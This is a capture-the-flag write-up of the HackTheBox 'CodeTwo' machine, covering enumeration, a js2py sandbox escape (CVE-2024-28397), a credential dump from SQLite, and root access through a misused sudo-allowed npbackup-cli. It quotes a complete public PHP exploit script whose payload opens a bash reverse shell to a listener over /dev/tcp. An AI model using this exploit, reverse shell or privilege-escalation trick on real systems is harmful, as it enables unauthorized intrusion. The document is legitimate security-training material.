# 🖥️ HackTheBox: CodeTwo Writeup

**Difficulty:** 🟢 Easy  
**Release Date:** 📅 August 16, 2025  

> 💡 *This machine felt like a spiritual successor to the HTB machine “Code” (April 2025). The initial foothold required digging into js2py, while privilege escalation came from abusing a backup utility. Overall, it was a rewarding box!*  

---

## 🔑 Initial Foothold: Pwning the User  

The target IP was provided, so I started with an **Nmap scan**.  

### 🔎 Nmap Scan Results  

```bash
nmap -sSVC -Pn -p- 10.10.11.82
```

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 8.2p1 Ubuntu |
| 8000 | HTTP    | Gunicorn 20.0.4      |

📌 Notable: `http://codetwo.htb:8000`  

I added the entry to `/etc/hosts`:  

```bash
echo "10.10.11.82 codetwo.htb" | sudo tee -a /etc/hosts
```

Visiting in browser → **Login & Registration** → Dashboard contained a **JavaScript sandbox**.  

---

## 🔎 Enumeration  

### Dirsearch  

```bash
dirsearch -u http://codetwo.htb:8000
```

Key finding:  

- `/download` → downloads the full source code as ZIP  

### Gobuster  

```bash
gobuster dir -u http://codetwo.htb:8000 -w wordlist.txt
```

👉 No additional useful results.  

---

## 📂 Source Code Disclosure  

Extracting the ZIP revealed:  

- `app.py` → sandbox logic with `js2py.disable_pyimport()`  
- `requirements.txt` → pinned `js2py==0.74`  
- `instance/` → contained SQLite database  

📌 Vulnerability found: **CVE-2024-28397 (js2py RCE)**  

---

## 💣 Exploitation  

### Step 1: Set listener  

```bash
nc -lvnp 4444
```

### Step 2: Execute exploit  

I used a **public PHP exploit PoC** (not mine).  

```php
<?php
require 'vendor/autoload.php';

class PyloadRCEExploit
{
    private $target;
    private $rport;
    private $targetUri;
    private $listenerIp;
    private $listenerPort;
    private $verbose;

    public function __construct($target, $rport, $targetUri, $listenerIp, $listenerPort, $verbose = false)
    {                                                                                                                                                                                                                                       
        $this->target = $target;                                                                                                                                                                                                            
        $this->rport = (int)$rport;                                                                                                                                                                                                         
        $this->targetUri = $targetUri !== null && strlen($targetUri) ? (strpos($targetUri, '/') === 0 ? $targetUri : "/{$targetUri}") : '/path_vulnerable';                                                                                 
        $this->listenerIp = $listenerIp;                                                                                                                                                                                                    
        $this->listenerPort = (int)$listenerPort;                                                                                                                                                                                           
        $this->verbose = $verbose;                                                                                                                                                                                                          
    }                                                                                                                                                                                                                                       
                                                                                                                                                                                                                                            
    private function colorText($text, $color)                                                                                                                                                                                               
    {                                                                                                                                                                                                                                       
        $colors = [                                                                                                                                                                                                                         
            'red' => "\033[0;31m",                                                                                                                                                                                                          
            'green' => "\033[0;32m",                                                                                                                                                                                                        
            'yellow' => "\033[0;33m",                                                                                                                                                                                                       
            'cyan' => "\033[0;36m",                                                                                                                                                                                                         
            'reset' => "\033[0m"                                                                                                                                                                                                            
        ];                                                                                                                                                                                                                                  
        return isset($colors[$color]) ? $colors[$color] . $text . $colors['reset'] : $text;                                                                                                                                                 
    }

    public function showBanner()
    {
        echo $this->colorText("=======================================\n", 'cyan');
        echo $this->colorText("     Exploit js2py CVE-2024-28397\n", 'cyan');
        echo $this->colorText("=======================================\n", 'cyan');
    }

    public function showUsage()
    {
        $usage = <<<USG
Usage: php {script} -t <target_ip> -l <listener_ip> [-p <target_port>] [-P <target_uri>] [-r <listener_port>] [-v]

Options:
  -t <target_ip>           Target IP (vulnerable server). Required.
  -l <listener_ip>         Listener IP (your IP to receive reverse shell). Required.
  -p <target_port>         Target port (default: 8000).
  -P <target_uri>          Target endpoint URI (default: /path_vulnerable).
  -r <listener_port>       Listener port (default: 4444).
  -v                       Verbose mode (prints HTTP response body).

Example:
  php {script} -t 10.10.10.10 -p 8000 -P /run_code -l 1.2.3.4 -r 4444 -v

USG;
        $usage = str_replace('{script}', basename(__FILE__), $usage);
        echo $this->colorText($usage, 'yellow');
    }

    private function validateIp($ip)
    {
        return filter_var($ip, FILTER_VALIDATE_IP) !== false;
    }

    private function validatePort($port)
    {
        return is_numeric($port) && (int)$port > 0 && (int)$port <= 65535;
    }

    public function run()
    {
        $this->showBanner();

        if (!$this->validateIp($this->target)) {
            echo $this->colorText("[-] Invalid target IP!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validatePort($this->rport)) {
            echo $this->colorText("[-] Invalid target port!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validateIp($this->listenerIp)) {
            echo $this->colorText("[-] Invalid listener IP!\n", 'red');
            $this->showUsage();
            exit(1);
        }
        if (!$this->validatePort($this->listenerPort)) {
            echo $this->colorText("[-] Invalid listener port!\n", 'red');
            $this->showUsage();
            exit(1);
        }

        echo $this->colorText("[*] Running exploit against {$this->target}:{$this->rport} (URI: {$this->targetUri})...\n", 'yellow');
        $payload = "bash -c 'bash -i >& /dev/tcp/{$this->listenerIp}/{$this->listenerPort} 0>&1'";
        $this->executeCommand($payload);
        echo $this->colorText("[+] Exploit executed. Check your listener.\n", 'green');
    }

    private function javascriptPayload($cmd)
    {
        $escapedCmd = addslashes($cmd);
        return <<<EOD
let command = "$escapedCmd"
let hacked, bymarve, n11
let getattr, obj

base = '__base__'
getattribute = '__getattribute__'
hacked = Object.getOwnPropertyNames({})
bymarve = hacked[getattribute]
n11 = bymarve("__getattribute__")
obj = n11("__class__")[base]
getattr = obj[getattribute]
sub_class = '__subclasses__';

function findpopen(o) {
    let result;
    for(let i in o[sub_class]()) {
        let item = o[sub_class]()[i]
        if(item.__module__ == "subprocess" && item.__name__ == "Popen") {
            return item
        }
        if(item.__name__ != "type" && (result = findpopen(item))) {
            return result
        }
    }
}

n11 = findpopen(obj)(command, -1, null, -1, -1, -1, null, null, true).communicate()
EOD;
    }

    private function executeCommand($cmd)
    {
        $client = new GuzzleHttp\Client();
        $javascriptPayload = $this->javascriptPayload($cmd);

        try {
            echo $this->colorText("[*] Sending payload...\n", 'yellow');
            $response = $client->post("http://{$this->target}:{$this->rport}{$this->targetUri}", [
                'headers' => [
                    'Host' => "{$this->target}:{$this->rport}",
                    'Content-Type' => 'application/json'
                ],
                'json' => [
                    'code' => $javascriptPayload
                ],
                'timeout' => 10
            ]);

            echo $this->colorText("[+] Status: " . $response->getStatusCode() . "\n", 'green');
            if ($this->verbose) {
                echo $this->colorText("[+] Response body: " . $response->getBody() . "\n", 'green');
            }

        } catch (Exception $e) {
            echo $this->colorText("[-] Error: {$e->getMessage()}\n", 'red');
        }
    }
}

// Parse command line options
$shortopts = "t:p:P:l:r:v";
$options = getopt($shortopts);

$target = isset($options['t']) ? $options['t'] : null;
$rport = isset($options['p']) ? $options['p'] : 8000;
$targetUri = isset($options['P']) ? $options['P'] : '/path_vulnerable';
$listenerIp = isset($options['l']) ? $options['l'] : null;
$listenerPort = isset($options['r']) ? $options['r'] : 4444;
$verbose = isset($options['v']);

if ($target === null || $listenerIp === null) {
    $exp = new PyloadRCEExploit("0.0.0.0", 8000, "/path_vulnerable", "0.0.0.0", 4444, false);
    $exp->showBanner();
    $exp->showUsage();
    exit(1);
}

$exploit = new PyloadRCEExploit($target, $rport, $targetUri, $listenerIp, $listenerPort, $verbose);
$exploit->run();
?>

```

🎯 **Result:** Reverse shell as user `app`.  

---

## 🐚 Looting Credentials  

Inside `/instance/`:  

```bash
sqlite3 users.db
sqlite> SELECT * FROM users;
```

Credentials dumped:  

```
marco : sweetangelbabylove
```

SSH in:  

```bash
ssh marco@10.10.11.82
```

🎉 **User flag obtained!**  

---

## 🚀 Privilege Escalation  

Check sudo permissions:  

```bash
sudo -l
```

Result:  

```
(ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

---

### 🔧 Abusing npbackup-cli  

Created config file `/home/marco/npbackup.conf`:  

```yaml
conf_version: "3.0"

repositories:
  myroot:
    source_dirs:
      - /home/root/
    target_dir: /tmp/myroot
    backup_type: full
    encryption: none
    compression: none

groups: {}
```

Run backup & dump root flag:  

```bash
sudo npbackup-cli -c /home/marco/npbackup.conf -b -f -s -v --repo-name myroot --repo-group default_group
sudo npbackup-cli -c /home/marco/npbackup.conf --repo-name myroot --repo-group default_group --dump /root/root.txt
```

🎉 **Root flag obtained!**  

---

## 📝 Conclusion  

✨ Key Takeaways:  

- Enumeration → Source code disclosure  
- Exploitation → **js2py RCE (CVE-2024-28397)**  
- Credential dump → SQLite DB → SSH pivot  
- Privilege escalation → **npbackup-cli abuse**  

⚡ This machine taught me the importance of carefully reviewing downloaded source code and looking for unusual binaries with sudo privileges.  
